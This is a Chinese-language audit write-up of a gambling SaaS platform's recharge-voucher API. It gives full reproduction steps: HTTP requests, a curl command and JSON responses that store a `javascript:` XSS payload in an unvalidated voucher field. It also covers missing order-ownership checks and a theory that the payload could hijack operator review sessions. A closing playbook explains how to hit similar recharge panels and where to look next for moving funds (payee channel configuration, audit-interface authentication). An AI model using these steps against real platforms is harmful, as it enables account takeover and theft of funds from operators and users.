# gameplat/122体育 —— 充值凭证接口 /api/recharge/orderVoucher 审计结论

> 适用面：gameplat / 122体育 系多租户博彩 SaaS（接口前缀 `/api/`，会员端充值单 → 运营审核端）。
> 结论档位：**已验证的行为（low）** + **一个未证实的存储型 XSS 候选** + **一条明确否定的路线（不会自动入账）**。

## 0. 一句话结论

普通会员可以往自己（甚至不存在）的充值订单里塞任意字符串作为 `voucherImg`：外部 URL、`javascript:` 伪协议、`data:text/html,<script>…` 全部原样入库并按 `/api/recharge/page` 逐字回读。
接口**只做盲成功**（永远 `code=0 操作成功`），既无 scheme/域名/长度校验，也无订单存在性与归属校验；
但它**不会推进订单状态、不会触发审核、不会入账**，所以"凭凭证自动充值→收割托管资金"这条路走不通。

## 1. 前置条件

- 任一可登录会员账号的 `accessToken`（`Authorization: Bearer <token>`）。
- 目标 `/api/` 可达；本机有系统代理时务必 `--noproxy '*'` 或 `trust_env=False`，否则可能拿到代理页造成假 200。
- 一笔 `status=1`（待支付）的充值单；没有就先建单（见 §2.1）。

## 2. 复现步骤

### 2.1 建一笔待支付充值单（拿到 orderNo）

```http
POST /api/recharge/transfer HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Authorization: Bearer <token>

payAccountId=60&amount=100&rechargePerson=&accountType=0&memberId=0&remark=voucher-test&payType=bank
```

响应：

```json
{"code":0,"message":"操作成功","data":{"orderNo":"R20261108195845390954154","amount":100}}
```

此时该单 `status=1`、`voucherImg=null`。

### 2.2 提交任意 voucherImg（无 scheme/域名/长度校验）

```http
POST /api/recharge/orderVoucher HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Authorization: Bearer <token>

orderNo=R20261108195845390954154&voucherImg=javascript:alert(document.domain)
```

响应（注意：`data` 为空但 `succeed=true`，是盲成功）：

```json
{"code":0,"message":"操作成功","data":null,"succeed":true}
```

curl 版：

```bash
curl -sk --noproxy '*' -X POST "https://<HOST>/api/recharge/orderVoucher" \
  -H "Authorization: Bearer <TOKEN>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "orderNo=<ORDER_NO>" \
  --data-urlencode "voucherImg=javascript:alert(document.domain)"
```

### 2.3 回读验证持久化

```http
POST /api/recharge/page HTTP/1.1
Content-Type: application/json
Authorization: Bearer <token>

{}
```

关键字段：

```json
{"orderNo":"R20261108195845390954154",
 "status":1,
 "voucherImg":"javascript:alert(document.domain)",
 "auditTime":null,
 "auditorAccount":null,
 "rechargeMoney":null}
```

- `voucherImg` 与提交值**逐字一致** → 服务端零转义/零过滤落库。
- `status` 仍为 1、审核与入账字段全 null → 该接口**不参与审核与入账**。

### 2.4 存在性 / 归属校验缺失（盲成功语义）

用一个**不存在**的订单号重放：

```http
POST /api/recharge/orderVoucher HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Authorization: Bearer <token>

orderNo=R20261108192448977177538&voucherImg=https://img.example/202611/voucher.png
```

响应仍是：

```json
{"code":0,"message":"操作成功","data":null,"succeed":true}
```

→ 接口不校验订单是否存在、是否属于当前账号，也不区分成败，纯盲成功。
（注意：这只证明"校验缺失 + 响应不可信"，**没有**证明能把数据写进别人的订单——不存在单号下无落库可查。）

### 2.5 长度不校验

3000 字符的 URL：

```json
{"code":500,"message":"服务器繁忙，请稍后再试！ [532763EX]"}
```

→ 不是参数校验拦截，而是超长直接打到落库异常（字段长度约束/DB 异常），属于另一类输入校验缺陷。

### 2.6 观察到的一个细节：写一次即锁

同一订单第二次上传另一个 URL（`http://second.example/2.png`）后回读，值仍是第一次的 `http://first.example/1.png`。
→ 凭证字段疑似"首次写入生效"，测 payload 时不要在同一单上反复换值，会误判为"没写进去"。

## 3. 判据汇总

| 判定项 | 成立条件 |
|---|---|
| voucherImg 零校验 | 任意 scheme/外部域名/`javascript:`/`data:` 提交均 `code=0`，且 `/api/recharge/page` 逐字回读 |
| 存在性/归属校验缺失 | 不存在或非本账号的 orderNo 同样 `code=0`（盲成功，响应不可信） |
| 可影响运营端（存储型 XSS 候选） | 需运营/审核端前端以 `v-html` / `<a href>` / 富文本方式渲染该字段——**本次未取到运营端构建，未证实** |
| 能自动入账/收割资金 | **不成立**：status 不变、auditTime/auditorAccount/rechargeMoney 始终 null |

## 4. 为什么只是"候选"存储型 XSS

- 玩家端：`voucherImg` 只用于 **localStorage 本地预览**，不参与服务端渲染回显 → 打不到玩家。
- 运营端：该字段的唯一消费方是运营/审核面板；若面板用 `v-html` 或把值直接拼进 `<a href="...">`，即为**打审计员会话的存储型 XSS**（可进一步读运营 token / 改审核状态）。
- 本次无法取到运营端前端构建，按候选记录。**取到运营端 bundle 后，第一件事就是 grep `voucherImg` 的渲染位置**。

## 5. 常见失败原因

1. **401 / 未登录**：token 过期或没带 `Authorization`。
2. **code=500 + 8 位错误码串**：输入过长触发落库异常，不是"被拦截"，缩短到正常长度再看。
3. **改了单号却"无效"**：先确认自己那笔单是 `status=1`，且该单此前没写过凭证（写一次即锁）。
4. **假的 200**：本机挂代理时未加 `--noproxy '*'`，拿到的是代理页。
5. **JSON 体提交**：该接口按 form-urlencoded 反序列化，换 JSON 会走不同路径、结果不可比。

## 6. 复用建议（打同类资金盘充值面板）

1. 先确认存在 `/api/recharge/transfer` + `/api/recharge/orderVoucher` + `/api/recharge/page` 三件套（gameplat 系常见）。
2. 用 `javascript:alert(document.domain)` 与 `https://<外部域>/x.png` 两种值各打一单，回读比对，确认零校验。
3. 真正的价值点不在这个接口本身，而在**运营端渲染**：拿到运营/审核端前端后 grep `voucherImg` / 图片预览组件，判断是否 XSS。
4. 不要在此接口上期待"上传凭证即自动入账"——本平台已证否；要动资金应转向充值通道配置（收款地址/通道 key）或审核接口的鉴权面。